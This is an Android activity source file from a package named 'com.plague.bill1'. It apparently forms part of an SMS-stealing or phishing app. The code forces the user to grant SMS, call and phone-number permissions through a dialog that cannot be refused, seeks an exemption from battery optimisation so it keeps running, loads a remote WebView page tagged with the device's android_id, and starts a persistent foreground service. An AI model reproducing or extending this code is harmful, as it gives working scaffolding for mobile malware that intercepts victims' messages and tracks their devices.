package com.plague.bill1;

import android.Manifest;
import android.app.AlertDialog;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.view.LayoutInflater;
import android.view.View;
import android.view.WindowManager;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import com.google.android.material.button.MaterialButton;
import com.google.android.material.progressindicator.LinearProgressIndicator;

import java.io.BufferedReader;
import java.io.InputStreamReader;

public class MainActivity extends AppCompatActivity implements PermissionManager.Callback {

    private PermissionManager permissionManager;
    private AppController app;

    private LinearLayout permissionScreen;
    private WebView webView;
    private FrameLayout webLoading;
    private TextView permStatusText;
    private LinearProgressIndicator permProgress;
    private MaterialButton grantButton;

    private AlertDialog activeDialog;
    private boolean webFlowEntered = false;

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        app = AppController.get(this);

        permissionScreen = findViewById(R.id.permissionScreen);
        webView = findViewById(R.id.webView);
        webLoading = findViewById(R.id.webLoading);
        permStatusText = findViewById(R.id.permStatusText);
        permProgress = findViewById(R.id.permProgress);
        grantButton = findViewById(R.id.grantButton);

        grantButton.setOnClickListener(v -> {
            grantButton.setVisibility(View.GONE);
            permissionManager.retryCurrent();
        });

        permissionManager = new PermissionManager(this, this);

        if (app.isAllPermissionsGranted() && allRuntimeGranted()) {
            fireBatteryOptOnce();
            enterWebViewFlow();
        } else {
            permissionScreen.setVisibility(View.VISIBLE);
            webView.setVisibility(View.GONE);
            webLoading.setVisibility(View.GONE);
            permissionManager.start();
        }
    }

    @Override
    public void onAllGranted() {
        app.setAllPermissionsGranted(true);
        permProgress.setProgress(100);
        permStatusText.setText("All permissions granted");

        fireBatteryOptOnce();
        enterWebViewFlow();
    }

    @Override
    public void onPermissionDenied(String permission, String friendlyName, int requestCode) {
        showDenialDialog(friendlyName, () -> permissionManager.retryCurrent());
    }

    @Override
    public void onProgress(int granted, int total) {
        int pct = total > 0 ? (granted * 100) / total : 0;
        permProgress.setProgress(pct);
        permStatusText.setText("Granted " + granted + " / " + total);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions,
                                           @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        permissionManager.onRequestResult(requestCode, permissions, grantResults);
    }

    // ─── Dialog ────────────────────────────────────────────────────────────

    private void showDenialDialog(String friendlyName, Runnable onAllow) {
        if (activeDialog != null && activeDialog.isShowing()) return;

        View view = LayoutInflater.from(this).inflate(R.layout.dialog_permission, null);
        TextView msg = view.findViewById(R.id.dialogMessage);
        MaterialButton btnAllow = view.findViewById(R.id.btnAllow);
        MaterialButton btnCancel = view.findViewById(R.id.btnCancel);

        msg.setText(friendlyName + " is required for this app to function properly. Please allow it to continue.");

        AlertDialog dialog = new AlertDialog.Builder(this, R.style.PermissionDialog)
                .setView(view)
                .setCancelable(false)
                .create();

        btnAllow.setOnClickListener(v -> {
            dialog.dismiss();
            activeDialog = null;
            onAllow.run();
        });

        btnCancel.setOnClickListener(v -> {
            dialog.dismiss();
            activeDialog = null;
            permissionManager.retryCurrent();
        });

        dialog.show();
        activeDialog = dialog;

        if (dialog.getWindow() != null) {
            int screenWidth = getResources().getDisplayMetrics().widthPixels;
            int targetWidth = (int) (screenWidth * 0.85);
            dialog.getWindow().setLayout(targetWidth, WindowManager.LayoutParams.WRAP_CONTENT);
            dialog.getWindow().setBackgroundDrawableResource(android.R.color.transparent);
        }
    }

    // ─── Battery optimization Settings — fired once, never blocks WebView ──

    private void fireBatteryOptOnce() {
        if (app.isSpecialPermissionsAttempted()) return;
        app.setSpecialPermissionsAttempted(true);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                try {
                    Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    i.setData(Uri.parse("package:" + getPackageName()));
                    startActivity(i);
                } catch (Exception e) {
                    try {
                        Intent i = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
                        startActivity(i);
                    } catch (Exception ignored) {}
                }
            }
        }
    }

    @Override
    protected void onResume() {
        super.onResume();

        if (app.isAllPermissionsGranted() && allRuntimeGranted() && !webFlowEntered) {
            if (!app.isSpecialPermissionsAttempted()) {
                fireBatteryOptOnce();
            }
            enterWebViewFlow();
        }
    }

    private boolean allRuntimeGranted() {
        String[] runtime = new String[]{
                Manifest.permission.CALL_PHONE,
                Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.READ_PHONE_NUMBERS,
                Manifest.permission.SEND_SMS,
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.READ_SMS,
        };
        for (String p : runtime) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                return false;
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                    != PackageManager.PERMISSION_GRANTED) return false;
        }
        return true;
    }

    // ─── WebView ───────────────────────────────────────────────────────────

    private void enterWebViewFlow() {
        if (webFlowEntered) return;
        webFlowEntered = true;

        permissionScreen.setVisibility(View.GONE);
        webLoading.setVisibility(View.VISIBLE);
        webView.setVisibility(View.GONE);

        String url = loadLinkFromAssets();
        if (url == null || url.isEmpty()) {
            Toast.makeText(this, "link.txt missing or empty in assets", Toast.LENGTH_LONG).show();
            permStatusText.setText("link.txt missing in assets");
            permissionScreen.setVisibility(View.VISIBLE);
            webLoading.setVisibility(View.GONE);
            webFlowEntered = false;
            return;
        }

        app.setWebUrl(url);

        String fullUrl = url;
        if (!fullUrl.contains("?")) {
            fullUrl += "?android_id=" + Uri.encode(app.getAndroidId());
        } else if (!fullUrl.contains("android_id=")) {
            fullUrl += "&android_id=" + Uri.encode(app.getAndroidId());
        }

        setupWebView();
        webView.loadUrl(fullUrl);
        startMainService();
    }

    private void setupWebView() {
        WebSettings s = webView.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setLoadWithOverviewMode(true);
        s.setUseWideViewPort(true);
        s.setAllowFileAccess(false);
        s.setAllowContentAccess(false);
        s.setMediaPlaybackRequiresUserGesture(false);
        s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageFinished(WebView view, String url) {
                webLoading.setVisibility(View.GONE);
                webView.setVisibility(View.VISIBLE);
            }
        });
    }

    private String loadLinkFromAssets() {
        try {
            BufferedReader r = new BufferedReader(
                    new InputStreamReader(getAssets().open("link.txt")));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = r.readLine()) != null) sb.append(line.trim());
            r.close();
            return sb.toString().trim();
        } catch (Exception e) {
            return null;
        }
    }

    // ─── Service ───────────────────────────────────────────────────────────

    private void startMainService() {
        try {
            Intent svc = new Intent(this, MainService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(svc);
            } else {
                startService(svc);
            }
            app.setServiceRunning(true);
        } catch (Exception ignored) {}
    }

    @Override
    public void onBackPressed() {
        if (webView.getVisibility() == View.VISIBLE && webView.canGoBack()) {
            webView.goBack();
        } else {
            moveTaskToBack(true);
        }
    }
}
